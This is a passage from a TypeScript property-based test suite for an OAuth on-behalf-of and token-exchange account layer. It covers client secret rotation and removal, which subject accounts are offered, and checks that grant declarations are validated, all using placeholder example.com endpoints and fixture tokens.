            issuer: HttpUrl.make(serviceTokenUrl),
            clientId: serviceClient.clientId,
            clientSecret: Redacted.make(service.secret),
          });
          const account = yield* h.connected({
            slot: "service",
            method: "obo",
            storedClient: stored.id,
            subjectAccount: subject.id,
          });
          const reconnecting = { slot: "service", method: "obo", reconnectAccount: account.id };

          service.secret = "rotated-secret";
          yield* h.oauthClients.update({
            owner: ownerA,
            client: stored.id,
            clientSecret: Redacted.make(service.secret),
          });
          yield* h.advance(21 * minute);
          expect(yield* settled(h.resolve(account.id))).not.toHaveProperty("fields");

          expect(yield* connectOutcome(h.connect(reconnecting))).toBe("completed");
          expect((yield* h.savedGrant(account.id))?.["oauthClient"]).toBe(stored.id);
          yield* h.advance(21 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_3" });

          yield* h.oauthClients.remove({ owner: ownerA, client: stored.id });
          const sent = h.requests.length;
          expect(yield* connectOutcome(h.connect(reconnecting))).toMatchObject({
            _tag: "OAuthClientNotFound",
          });
          expect(h.requests).toHaveLength(sent);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "subject-account-options": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const shortTokenUrl = "https://short.example/oauth/token";
      const goneTokenUrl = "https://gone.example/oauth/token";
      const server: TokenServer = ({ url, form }) => {
        if (url === goneTokenUrl && form["grant_type"] === "refresh_token")
          return refused("invalid_grant", "refresh token revoked");
        if (url === shortTokenUrl) return issued({ access_token: "short_access" });
        return url === idpTokenUrl || url === serviceTokenUrl || url === goneTokenUrl
          ? issued({ access_token: "issued_access", refresh_token: "issued_refresh" })
          : unknownEndpoint;
      };
      const signingIn = (name: string, tokenUrl: string, scopes: ReadonlyArray<string>) =>
        providerDefinition(name, {
          "sign-in": oauthMethod({
            grant: "authorization_code",
            authorizationUrl: idpAuthorizationUrl,
            tokenUrl,
            tokenEndpointAuthMethod: "client_secret_basic",
            scopes: [...scopes],
          }),
        });

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const offered = (
            field: "access_token" | "id_token",
            reconnect?: AccountId,
          ): Effect.Effect<ReadonlyArray<AccountId>, unknown> =>
            h.accounts
              .subjectAccountOptions({ owner: ownerA, field, reconnect })
              .pipe(Effect.map((options) => options.map((option) => option.id)));
          const signedIn = (slot: string) => h.signIn({ ...idpClient, slot });
          yield* h.require("idp", browserIdp);
          yield* h.require("plain", signingIn("plain", idpTokenUrl, ["profile"]));
          yield* h.require("short", signingIn("short", shortTokenUrl, ["openid"]));
          yield* h.require("gone", signingIn("gone", goneTokenUrl, ["openid"]));
          yield* h.require("machine", providerDefinition("machine", machineIdp.auth));
          yield* h.require("machine", providerDefinition("machine", machineIdp.auth), appB);
          yield* h.require("vault", providerDefinition("vault", { token: secretsMethod(["key"]) }));
          yield* h.require("service", exchangingService(grant));
          yield* h.require(
            "relay",
            providerDefinition("relay", {
              obo: oauthMethod({
                grant,
                tokenUrl: serviceTokenUrl,
                tokenEndpointAuthMethod: "client_secret_basic",
                scopes: ["openid"],
              }),
            }),
          );

          const browser = yield* signedIn("idp");
          const plain = yield* signedIn("plain");
          const short = yield* signedIn("short");
          const gone = yield* signedIn("gone");
          const machine = yield* h.connected({ ...idpClient, slot: "machine" });
          yield* h.connected({ ...idpClient, slot: "machine", owner: ownerB, app: appB });
          yield* h.connectSecrets({ slot: "vault", fields: { key: "vault_key" } });
          const first = yield* h.connected({ ...serviceClient, subjectAccount: browser.id });
          const second = yield* h.connected({ ...serviceClient, subjectAccount: first.id });
          const relay = yield* h.connected({
            ...serviceClient,
            slot: "relay",
            subjectAccount: machine.id,
          });
          yield* settled(h.renewRejected(gone.id, "issued_access"));
          expect(yield* h.signInState(gone.id)).toBe("reconnect");

          const sorted = (...accounts: ReadonlyArray<{ readonly id: AccountId }>) =>
            accounts.map((account) => account.id).toSorted();
          expect(yield* offered("access_token")).toEqual(
            sorted(browser, plain, short, machine, first, second, relay),
          );
          expect(yield* offered("access_token", first.id)).toEqual(
            sorted(browser, plain, short, machine, relay),
          );
          expect(yield* offered("access_token", browser.id)).toEqual(
            sorted(plain, short, machine, relay),
          );
          expect(yield* offered("id_token")).toEqual(sorted(browser, relay));
          const among = (accounts: ReadonlyArray<{ readonly id: AccountId }>) =>
            h.accounts
              .subjectAccountOptions({
                owner: ownerA,
                field: "access_token",
                accounts: accounts.map((account) => account.id),
              })
              .pipe(Effect.map((options) => options.map((option) => option.id)));
          expect(yield* among([short, gone, browser])).toEqual(sorted(short, browser));
          expect(yield* among([])).toEqual([]);
          expect(
            yield* h.accounts.subjectAccountOptions({ owner: ownerB, field: "access_token" }),
          ).toMatchObject([{ label: "Default", providerName: "machine" }]);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "declaration-validation": property(
    {
      authMethod: Schema.Literals(["client_secret_basic", "client_secret_post"]),
      field: Schema.Literals(["access_token", "id_token"]),
    },
    ({ authMethod, field }) =>
      Effect.sync(() => {
        const declaration = {
          tokenUrl: serviceTokenUrl,
          tokenEndpointAuthMethod: authMethod,
          scopes: ["api:read"],
        };
        const tokenExchange = {
          ...declaration,
          grant: "token_exchange",
          subjectTokenField: field,
          audience: "https://api.downstream.example",
        };
        const jwtBearer = {
          ...declaration,
          grant: "jwt_bearer",
          requestedTokenUse: "on_behalf_of",
        };
        for (const valid of [tokenExchange, jwtBearer]) expect(declaring(valid)).not.toThrow();
        for (const invalid of [
          { ...jwtBearer, subjectTokenSource: { type: "account", field: "id_token" } },
          { ...declaration, grant: "token_exchange", subject_token_field: "id_token" },
          { ...tokenExchange, subjectTokenField: "refresh_token" },
          { ...jwtBearer, audience: tokenExchange.audience },
          { ...jwtBearer, subjectTokenField: "subject_token" },
          { ...tokenExchange, requestedTokenUse: jwtBearer.requestedTokenUse },
        ])
          expect(declaring(invalid)).toThrow(DeclarationInvalid);
      }),
    { runs: 4 },
  ),
});
